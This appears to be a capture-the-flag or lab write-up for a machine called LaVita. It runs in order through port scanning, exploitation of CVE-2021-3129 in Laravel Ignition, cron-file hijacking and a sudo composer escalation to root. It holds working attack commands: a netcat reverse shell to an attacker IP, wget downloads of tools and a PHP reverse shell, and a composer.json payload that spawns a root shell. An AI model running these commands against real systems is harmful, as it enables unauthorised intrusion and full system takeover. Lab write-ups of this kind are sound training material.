# LaVita

## Initial access

Ran an automated enumeration scan against the target host.

```
sudo autorecon 192.168.236.38
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.4p1 Debian 5+deb11u2 (protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.56 ((Debian)))
  - Additional webpages:
    - `http://192.168.236.38/login`
    - `http://192.168.236.38/register`
    - `http://192.168.236.38/password/reset`
    - `http://192.168.236.38/logout`
    - `http://192.168.236.38/robots.txt`
    - `http://192.168.236.38/web.config`
    - `http://192.168.236.38/w3images/`
    - `http://192.168.236.38/css/`
    - `http://192.168.236.38/js/`

Navigated to `http://192.168.236.38`, which is a website mentioning Laravel but no specific version.

Checked `http://192.168.236.38/robots.txt`:

```
User-agent: *
Disallow:
```

Navigated to `http://192.168.236.38/password`, which returned a 404 page that specified the Laravel version: **8.4.0**.

Searched online for Laravel 8.4.0 vulnerabilities and found CVE-2021-3129, an unauthenticated remote code execution vulnerability in Laravel Ignition. The exploit requires debug mode to be turned on.

Found a proof-of-concept exploit script: [GitHub — miko550/CVE-2021-3129](https://github.com/miko550/CVE-2021-3129)

Created a new account at `http://192.168.236.38/register`. After logging in, found an option on the dashboard to enable debug mode (`APP_DEBUG`).

Ran the unauthenticated RCE script to spawn a reverse shell and caught it with `penelope`:

```
python3 CVE-2021-3129.py -t "http://192.168.236.38/" -c "busybox nc 192.168.45.208 80 -e bash"
[*] Try to use monolog_rce1 for exploitation.
[+] PHPGGC found. Generating payload and deploy it to the target
[*] Result:

# penelope
www-data@debian:/$ whoami
www-data
```

Retrieved the `local.txt` flag:

```
www-data@debian:/$ find / -name local.txt 2>/dev/null
/home/skunk/local.txt

www-data@debian:/$ cat /home/skunk/local.txt
874b5da9bef459ff35362fe87cf3b542
```

## Privilege escalation

Uploaded `linpeas.sh` for privilege escalation enumeration. On the attacking machine, started a Python HTTP server:

```
# Host
python3 -m http.server 443

ip a
inet 192.168.45.208/24

# Target
www-data@debian:/$ cd /tmp
www-data@debian:/tmp$ which wget
/usr/bin/wget

www-data@debian:/tmp$ wget http://192.168.45.208:443/linux/enum/linpeas.sh
```

Ran `linpeas.sh` to enumerate privilege escalation vectors:

```
www-data@debian:/tmp$ chmod +x linpeas.sh
www-data@debian:/tmp$ ./linpeas.sh
```

`linpeas.sh` breaks halfway through on this box.

Monitored for hidden processes using `pspy64`:

```
www-data@debian:/tmp$ wget http://192.168.45.208:443/linux/enum/pspy64

www-data@debian:/tmp$ chmod +x pspy64
www-data@debian:/tmp$ ./pspy64
...
2026/12/01 11:27:01 CMD: UID=1001  PID=25183  | /usr/bin/php /var/www/html/lavita/artisan clear:pictures
2026/12/01 11:27:01 CMD: UID=1001  PID=25184  | /usr/bin/php /var/www/html/lavita/artisan clear:pictures
2026/12/01 11:27:01 CMD: UID=1001  PID=25186  | sh -c stty -a | grep columns
2026/12/01 11:27:01 CMD: UID=1001  PID=25185  | stty -a
2026/12/01 11:27:01 CMD: UID=1001  PID=25187  | /usr/bin/php /var/www/html/lavita/artisan clear:pictures
2026/12/01 11:27:01 CMD: UID=1001  PID=25189  | sh -c stty -a | grep columns
2026/12/01 11:27:01 CMD: UID=1001  PID=25188  | stty -a
2026/12/01 11:27:01 CMD: UID=1001  PID=25190  | /usr/bin/php /var/www/html/lavita/artisan clear:pictures
2026/12/01 11:27:01 CMD: UID=1001  PID=25191  | rm -Rf /var/www/html/lavita/public/images/*
```

A cron job running `/usr/bin/php /var/www/html/lavita/artisan clear:pictures` every minute as UID 1001 (the `skunk` user) was identified.

Checked if `/var/www/html/lavita/artisan` is writable by `www-data`:

```
www-data@debian:/tmp$ ls -al /var/www/html/lavita/artisan
-rwxr-xr-x 1 www-data www-data 1686 Nov 10  2020 /var/www/html/lavita/artisan
```

The file is owned by `www-data` and writable. Downloaded a PHP reverse shell and overwrote `/var/www/html/lavita/artisan` with it, so the next cron execution would deliver a shell as `skunk`:

```
www-data@debian:/tmp$ wget http://192.168.45.208:443/reverse_shell.php
www-data@debian:/tmp$ mv reverse_shell.php /var/www/html/lavita/artisan
```

Caught the reverse shell with `penelope`:

```
skunk@debian:/$ whoami
skunk
```

Checked sudo privileges:

```
skunk@debian:/$ sudo -l
Matching Defaults entries for skunk on debian:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User skunk may run the following commands on debian:
    (ALL : ALL) ALL
    (root) NOPASSWD: /usr/bin/composer --working-dir\=/var/www/html/lavita *
```

`skunk` has full `sudo` access and can run `composer` as root without a password from the `/var/www/html/lavita` directory. Referenced [GTFOBins — composer](https://gtfobins.org/gtfobins/composer/#shell): by writing a malicious `composer.json` into the working directory, the `run-script` command can be used to execute arbitrary commands as root.

```
# skunk
skunk@debian:/$ echo '{"scripts":{"x":"/bin/sh"}}' > /var/www/html/lavita/composer.json
bash: /var/www/html/lavita/composer.json: Permission denied

# www-data
www-data@debian:/tmp$ echo '{"scripts":{"x":"/bin/sh"}}' > /var/www/html/lavita/composer.json
```

The `skunk` user does not have write permissions to `/var/www/html/lavita`, so the `composer.json` payload must be created from the `www-data` shell.

Gained a privileged shell:

```
skunk@debian:/$ sudo /usr/bin/composer --working-dir\=/var/www/html/lavita run-script x
Do not run Composer as root/super user! See https://getcomposer.org/root for details
Continue as root/super user [yes]? yes
> /bin/sh
# whoami
root
```

Retrieved the `proof.txt` flag:

```
# cd /root
# cat proof.txt
64b238a95481b15e0aa143af1fe6b53e
```
